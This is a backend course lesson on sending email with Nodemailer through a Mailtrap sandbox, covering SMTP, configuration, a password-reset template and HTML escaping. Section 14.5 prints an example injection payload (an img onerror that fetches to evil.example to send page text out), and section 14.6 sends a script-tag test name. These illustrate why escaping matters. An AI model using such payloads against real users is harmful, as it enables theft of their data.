# Class 14: Sending Email — Nodemailer & Mailtrap

> **Time budget**: 1 hour (≈ 45 min teach + 15 min practice)
> **Prerequisites**: Class 13 (profile and change-password endpoints working)

## What You Will Learn

- What **SMTP** is, and why your code never delivers email itself.
- How to set up a free **Mailtrap Sandbox** — a captured inbox that cannot reach real people.
- How to build a Nodemailer **transporter**, and why we build it **lazily**.
- How to write an HTML email that actually renders, with a plain-text fallback.
- Why you must **escape** user input before putting it in an email.

---

## Where we are

Everything so far has been request in, response out. Today your server reaches outward for the first time.

```
src/
├── config/
│   └── mail.ts             # NEW — the transporter
└── services/
    └── mailService.ts      # NEW — sendMail, and our one template
```

This class builds the machinery; Class 15 uses it for forgot-password. We split them because *sending email* and *designing a safe reset flow* are two large ideas, and neither deserves to be rushed.

---

## 14.1 Your code does not deliver email

A tempting mental model: my server connects to `gmail.com` and drops off a message. That is not how it works, and understanding why saves confusion later.

Email delivery is its own system, decades older than your API, run by servers that speak **SMTP** (Simple Mail Transfer Protocol). Your application does not join that system. It **hands a message to a mail server** and that server takes responsibility.

```
Your API  ──SMTP──▶  Mail server  ──▶  ...  ──▶  Recipient's inbox
          (you stop                    (out of your hands)
           here)
```

### Why you cannot just run your own

You could install a mail server. Nothing you sent would arrive.

Modern spam filtering means an unknown server sending mail is assumed to be a spammer until proven otherwise. To be trusted you need a clean IP address with a reputation, correct **SPF**, **DKIM** and **DMARC** DNS records, reverse DNS, and weeks of consistent low-volume sending. Residential and most cloud IP addresses are blocked outright, and port 25 is usually closed by the ISP anyway.

So everybody uses a service: SendGrid, Amazon SES, Mailgun, Postmark, Resend. You hand them the message; they own the reputation.

> **The post box analogy.** You do not drive your letter to the recipient's house. You put it in a post box, and Royal Mail — an organisation with vans, sorting offices and an established right to knock on doors — delivers it. Your code's job ends at the post box. **SMTP is the post box.**

### A word on `nodemailer.createTestAccount()`

You may meet this in tutorials: Nodemailer can generate a throwaway inbox at Ethereal on the fly. It is clever and genuinely useful — but the credentials change every run, so you cannot keep a browser tab open and watch messages pile up across a whole class. We use Mailtrap, where the inbox is yours and stays put.

---

## 14.2 Mailtrap Sandbox

For learning, a real email service is the wrong tool. You do not want to prove your deliverability, you want to see what your code produced — and you absolutely do not want a loop in your reset code mailing a real stranger forty times.

**Mailtrap Sandbox** is a **captured inbox**. It speaks SMTP exactly like a real mail server, accepts your message, and then simply **keeps it** and shows it to you in a web page. Nothing is delivered. Nothing escapes.

| | Real service | Mailtrap Sandbox |
| --- | --- | --- |
| Reaches real people | Yes | **Never** |
| Needs a verified domain | Usually | No |
| Safe to send to a classmate's address by mistake | **No** | Yes — it goes nowhere |
| Shows you the raw HTML, spam score, broken links | No | Yes |
| Free for a course | Limited | Yes |

> **This is not a toy.** Professional teams use Mailtrap for exactly this, on staging environments, so a test run can never email a real customer. Being able to explain the difference between a sandbox and a production mail service is a genuinely good thing to say in a viva.

### Setting it up

1. Go to [mailtrap.io](https://mailtrap.io) and sign up — free, no card.
2. In the sidebar choose **Email Testing** → **Inboxes**. You get one called *My Inbox*.
3. Open it and find the **SMTP Settings** tab.
4. From the **Integrations** dropdown choose **Nodemailer**.

**Behaviour:** Mailtrap shows a code snippet containing a host, a port, and a unique username and password:

```js
host: "sandbox.smtp.mailtrap.io",
port: 587,
auth: {
  user: "a1b2c3d4e5f6g7",
  pass: "h8i9j0k1l2m3n4"
}
```

> **Make sure you are in *Email Testing*, not *Email Sending*.** Mailtrap offers both. *Email Sending* delivers to real people and needs a verified domain. The host you want contains the word **sandbox**.

### Into `.env`

```bash
# backend/.env  — add these
SMTP_HOST=sandbox.smtp.mailtrap.io
SMTP_PORT=587
MAIL_SECURE=false
SMTP_USERNAME=your-mailtrap-username
SMTP_PASSWORD=your-mailtrap-password
SMTP_DEFAULT_FROM=no-reply@todo-app.example
OTP_EXPIRY_MINUTES=10
```

And the matching entries in the committed `.env.example`, with fake values:

```bash
# Mail settings for password-reset codes (Classes 14–15).
# Mailtrap Sandbox is a CAPTURED inbox -- messages never reach real people,
# so it is safe for classroom use. Get your own credentials from
# https://mailtrap.io -> Email Testing -> your inbox -> SMTP Settings.
SMTP_HOST=sandbox.smtp.mailtrap.io
SMTP_PORT=587
# true only for port 465. Port 587 starts plain and upgrades to TLS.
MAIL_SECURE=false
SMTP_USERNAME=<your mailtrap sandbox username>
SMTP_PASSWORD=<your mailtrap sandbox password>
SMTP_DEFAULT_FROM=no-reply@todo-app.example

# How many minutes a password-reset code stays valid.
OTP_EXPIRY_MINUTES=10
```

> **`SMTP_DEFAULT_FROM` can be anything in a sandbox**, because nothing is delivered and nobody can reply. In production it must be an address on a domain you control and have verified — otherwise your mail is treated as forgery, which is precisely what SPF and DKIM exist to detect.

### Ports and `MAIL_SECURE`

| Port | How encryption starts | `MAIL_SECURE` |
| --- | --- | --- |
| 587 | Plain, then upgrades to TLS (**STARTTLS**) | `false` |
| 465 | TLS from the first byte | `true` |
| 25 | Server-to-server, usually blocked | — |

Both 587 and 465 end up encrypted. They differ only in *when* encryption begins. Get the pairing wrong — `MAIL_SECURE=true` on port 587 — and the connection hangs with no useful error, which is a miserable twenty minutes. Use 587 with `false`.

---

## 14.3 The transporter

A **transporter** is Nodemailer's object representing a connection to a mail server. You build it once and reuse it.

```ts
// backend/src/config/mail.ts
// Class 14 — the Nodemailer transporter, pointed at Mailtrap Sandbox.
import nodemailer, { type Transporter } from "nodemailer";

let cached: { transporter: Transporter; from: string } | null = null;

/**
 * Builds the transporter the first time it is needed, then reuses it.
 *
 * Doing this lazily (instead of at start-up) means a student who has not
 * filled in the SMTP values yet can still run the server and use every
 * route that does not send email.
 */
export function getMailer(): { transporter: Transporter; from: string } {
  if (cached) return cached;

  const host = process.env.SMTP_HOST;
  const user = process.env.SMTP_USERNAME;
  const pass = process.env.SMTP_PASSWORD;
  const from = process.env.SMTP_DEFAULT_FROM;

  if (!host || !user || !pass || !from) {
    throw new Error(
      "Mail settings missing. Set SMTP_HOST, SMTP_USERNAME, SMTP_PASSWORD and SMTP_DEFAULT_FROM in .env"
    );
  }

  const transporter: Transporter = nodemailer.createTransport({
    host,
    port: Number(process.env.SMTP_PORT) || 587,
    // Port 587 starts as plain text and upgrades to TLS (STARTTLS), so
    // `secure` is false. `secure: true` means "use TLS from the very first
    // byte", which is what port 465 expects.
    secure: process.env.MAIL_SECURE === "true",
    auth: { user, pass },
  });

  cached = { transporter, from };
  return cached;
}
```

### Why lazily, and not at start-up?

Compare with `config/database.ts` from Class 6, which connects immediately and exits the process on failure. Why treat email differently?

Because the consequences differ. **No database means nothing works** — every endpoint needs it, so refusing to start is honest. **No email configuration means one feature does not work.** If this file ran at start-up and threw, a student who has not reached Mailtrap yet could not run the server at all, and could not test login, todos or anything else.

So we check the settings at the moment the first email is sent. Everything else carries on regardless, and the error — when it comes — names the exact variables to fill in.

### Why cache it?

```ts
let cached: { transporter: Transporter; from: string } | null = null;
if (cached) return cached;
```

Creating a transporter opens a connection pool. Building a new one per email would mean a fresh SMTP handshake — connect, negotiate TLS, authenticate — every time, which is slow and rude to the mail server. We build one and keep it for the life of the process.

> **`Number(process.env.SMTP_PORT) || 587`** — the same point as Class 4: everything in `process.env` is a string, and Nodemailer wants a number. And `process.env.MAIL_SECURE === "true"` because the *string* `"false"` is truthy in JavaScript. `if ("false")` runs. Comparing to the text is the only correct way.

---

## 14.4 The mail service

`config/mail.ts` knows *how to connect*. `services/mailService.ts` knows *what to send*.

```ts
// backend/src/services/mailService.ts
// Class 14 — a thin wrapper around the transporter, plus our one email template.
import { getMailer } from "../config/mail";

interface SendMailOptions {
  to: string;
  subject: string;
  html: string;
  text?: string;
}

export async function sendMail(opts: SendMailOptions): Promise<void> {
  const { transporter, from } = getMailer();

  await transporter.sendMail({
    from,
    to: opts.to,
    subject: opts.subject,
    html: opts.html,
    // Nodemailer can generate a plain-text fallback itself, but supplying our
    // own lands better with strict email clients.
    text: opts.text ?? stripHtml(opts.html),
  });
}

/** Rough HTML → text, good enough for a fallback body. */
function stripHtml(html: string): string {
  return html
    .replace(/<br\s*\/?>/gi, "\n")
    .replace(/<\/(p|div|h[1-6])>/gi, "\n")
    .replace(/<[^>]+>/g, "")
    .replace(/\s+\n/g, "\n")
    .trim();
}
```

### Why a plain-text version at all?

Every email should carry both an HTML and a plain-text body. The recipient's client picks one.

- Some people read mail as plain text by choice.
- Screen readers handle text far better than table-based HTML.
- **Spam filters distrust HTML-only mail** — a missing text part is a well-known signal, and a password reset that lands in spam is a support ticket.

`stripHtml` is a rough tag remover. It is not a general-purpose HTML parser and does not need to be: it only ever sees our own template.

---

## 14.5 The template, and escaping

```ts
/**
 * The password-reset email.
 *
 * Returns the pieces rather than sending, so the controller stays in charge
 * of when (and whether) anything is actually sent.
 */
export function passwordResetEmail(params: {
  name: string;
  code: string;
  expiresInMinutes: number;
}): { subject: string; html: string } {
  const subject = "Your Todo App password reset code";

  const html = `
    <div style="font-family: system-ui, sans-serif; max-width: 480px; margin: 0 auto; padding: 24px; color: #111;">
      <h2 style="margin-top: 0;">Reset your Todo App password</h2>
      <p>Hi ${escapeHtml(params.name)},</p>
      <p>
        Use the code below to reset your password. It expires in
        <strong>${params.expiresInMinutes} minutes</strong> and can only be used once.
      </p>
      <div style="font-size: 32px; letter-spacing: 8px; font-weight: bold; text-align: center; padding: 24px; background: #f6f6f6; border-radius: 8px; margin: 24px 0;">
        ${params.code}
      </div>
      <p style="color: #666; font-size: 13px;">
        If you did not request this, you can safely ignore this email — your password will not change.
      </p>
    </div>
  `;

  return { subject, html };
}

/**
 * Never drop raw user input straight into an HTML email.
 * A name like `<script>...` would otherwise travel with the message.
 */
function escapeHtml(value: string): string {
  return value
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}
```

### It returns the email; it does not send it

```ts
const { subject, html } = passwordResetEmail({ name, code, expiresInMinutes });
await sendMail({ to: user.email, subject, html });
```

Two steps on purpose. Building the message is pure string work with no side effects — easy to read, easy to test, and it never surprises you by contacting the internet. The controller decides whether to actually send.

### Why `escapeHtml` is not optional

Look closely at `Hi ${escapeHtml(params.name)}`. The name came from a registration form, which means it came from a stranger.

Someone registers with the name:

```
<img src=x onerror="fetch('https://evil.example/?c='+document.body.innerText)">
```

Our validator (Class 9) accepts it — it is 2–50 characters of text. Drop it into HTML unescaped and that tag is now in the email body. Web-based mail clients strip most of this, but not all of them, not reliably, and the ones that do not are the ones your users have.

`escapeHtml` turns `<` into `&lt;`, so it renders as harmless text — the recipient sees the odd name, and nothing executes.

> **The rule: escape every piece of user-supplied data at the point you put it into HTML.** Note what is *not* escaped: `params.code` and `params.expiresInMinutes`, because our own server generated both. Escape what came from outside; you may trust what you made yourself.

### Writing HTML for email is not writing HTML for the web

Email clients — Outlook especially — support a subset of HTML roughly twenty years behind a browser. Hence the ugly `style="..."` on every element.

| Works in email | Avoid |
| --- | --- |
| Inline `style` attributes | `<style>` blocks, external CSS |
| Tables for layout | Flexbox, Grid |
| `<div>` with explicit padding | `position`, `float` |
| Web-safe font stacks | Web fonts |
| Hex colours | CSS variables |

No JavaScript runs in email. No external stylesheet is reliable. **Inline styles, simple structure, test it.**

> **This is why a code is better than a link.** A clickable reset link needs a correct, absolute URL to your deployed front end, and corporate mail scanners routinely *visit* links to check them — which would consume a one-time reset token before the user clicked. A six-digit code the user types has none of those problems. That is Class 15's design, and now you know why.

---

## 14.6 Try it

A temporary route, right at the end of `index.ts` before the 404 handler:

```ts
// TEMPORARY — delete at the end of this class.
import { passwordResetEmail, sendMail } from "./services/mailService";

app.post("/api/test-email", async (req: Request, res: Response) => {
  try {
    const { subject, html } = passwordResetEmail({
      name: req.body.name || "Asha Rai",
      code: "123456",
      expiresInMinutes: 10,
    });

    await sendMail({ to: "anyone@example.com", subject, html });

    res.json({ data: { message: "Email sent — check Mailtrap" } });
  } catch (error: unknown) {
    const message = error instanceof Error ? error.message : "Unknown error";
    console.error("test-email error:", error);
    res.status(500).json({ message });
  }
});
```

```bash
curl -X POST http://localhost:4000/api/test-email \
  -H "Content-Type: application/json" -d '{"name":"Asha Rai"}'
```

**Behaviour:** `{"data":{"message":"Email sent — check Mailtrap"}}`. Switch to your Mailtrap inbox tab.

**Behaviour:** a message from `no-reply@todo-app.example` to `anyone@example.com`, subject *Your Todo App password reset code*, with the heading, a greeting, and `123456` in large spaced-out digits on a grey panel.

Note the address: `anyone@example.com` does not exist and nobody received anything. That is the sandbox doing its job.

### Four things to do in Mailtrap now

1. **HTML tab** — the rendered email, as a recipient sees it.
2. **Text tab** — your `stripHtml` fallback. Check it is readable and that the code is on its own line.
3. **Raw tab** — the actual SMTP message, headers and all. This is what really crossed the network.
4. **Spam Analysis / Check** — Mailtrap scores your message. Interesting, and it is where a missing text part would be flagged.

### Now try the attack

```bash
curl -X POST http://localhost:4000/api/test-email \
  -H "Content-Type: application/json" \
  -d '{"name":"<b>BOLD</b> <script>alert(1)</script>"}'
```

**Behaviour:** the email reads, literally, `Hi <b>BOLD</b> <script>alert(1)</script>,`. Nothing is bold and nothing executes. Look at the **Raw** tab and you will see `&lt;b&gt;BOLD&lt;/b&gt;` — the escaping, visible.

Now comment out `escapeHtml` so it is `Hi ${params.name},` and send it again.

**Behaviour:** "BOLD" renders in bold. The `<script>` is probably stripped by Mailtrap's viewer — but **the bold tag proves your markup was injected**, and a different client might not be so careful. Put `escapeHtml` back.

Finally, test the missing-configuration path. Comment out `SMTP_PASSWORD` in `.env` and restart.

**Behaviour:** the server starts normally, `/api/health` works, login works — and only `/api/test-email` fails, with `Mail settings missing. Set SMTP_HOST, SMTP_USERNAME, ...`. That is the lazy transporter earning its place.

**Delete the temporary route**, then commit:

```bash
git add .
git commit -m "Add Nodemailer transporter and mail service"
```

---

## 14.7 When things go wrong

| Message | Cause | Fix |
| --- | --- | --- |
| `Invalid login: 535 Authentication failed` | Wrong Mailtrap credentials | Copy them again. Check you are in **Email Testing**, not Email Sending |
| Hangs, then `Connection timeout` | `MAIL_SECURE=true` on port 587 | Set it to `false`, or use port 465 |
| `Mail settings missing...` | A `SMTP_` variable is absent | Check all four, and that `dotenv` is the first import |
| `getaddrinfo ENOTFOUND` | Host typo | It is `sandbox.smtp.mailtrap.io` |
| Nothing in the inbox, no error | Sent to a different inbox | Check you copied credentials from the inbox you are looking at |
| Email arrives with no styling | Used a `<style>` block | Inline styles only |
| Email looks fine in Mailtrap, broken in Outlook | Outlook is far stricter | Tables for layout, inline styles |
| `self signed certificate in certificate chain` | Corporate network interception | Try a phone hotspot |
| Blank or tag-filled text version | `stripHtml` met unexpected markup | Pass an explicit `text` for that message |

---

## Practice Exercises

1. **A welcome email (15 minutes)** — Add a `welcomeEmail({ name })` function to `mailService.ts` returning a subject and a short HTML body that greets the user by name and mentions one thing they can do in the app. Escape the name. Send it from a temporary route and check all three Mailtrap tabs. Delete the route afterwards.

2. **Break the port pairing** — Set `MAIL_SECURE=true` while leaving `SMTP_PORT=587`, and try to send. Record exactly what happens and how long it takes. Then set `SMTP_PORT=465` with `MAIL_SECURE=true` and confirm it works. Write one sentence on the difference between the two ports.

3. **Test the escaping properly** — Send your welcome email with the name `Asha & "The <Great>" O'Rai`. In Mailtrap's **Raw** tab, find the escaped version and write down what each of the five characters became. Then explain why `&` must be escaped *first* in `escapeHtml` — what would happen if it ran last?

4. **Hook it into register** — Send the welcome email at the end of `register`, wrapped in its own `try`/`catch` so a mail failure cannot turn a successful registration into a 500. Test it with Mailtrap working, then with `SMTP_PASSWORD` commented out, and confirm registration still returns 201 both times. Write one sentence on why that `try`/`catch` matters.

---

## Key Takeaways

- Your code does not deliver email. It hands a message to a mail server over **SMTP**, and that server takes over.
- Running your own mail server is impractical — deliverability depends on IP reputation, SPF, DKIM and DMARC. Everybody uses a service.
- **Mailtrap Sandbox** is a captured inbox: real SMTP, nothing delivered. Safe for a classroom, and used professionally on staging.
- Use **port 587 with `MAIL_SECURE=false`**. The mismatched pairing hangs with no useful error.
- `process.env.MAIL_SECURE === "true"` — the string `"false"` is **truthy**, so never test it directly.
- Build the transporter **lazily and cache it**: no email configuration should break features that do not send email, and a new SMTP handshake per message is wasteful.
- Always send **HTML and plain text**. HTML-only mail is a spam signal, and a reset email in spam is a support ticket.
- **Escape every piece of user input** you put into HTML. Values your own server generated do not need it.
- Email HTML is twenty years behind the web: **inline styles, tables, no JavaScript**.
- Build the message in one function and send it in another, so composing has no side effects.
- Next class: **Class 15 — Forgot & Reset Password**: the machinery is ready; now design a flow that cannot be abused.
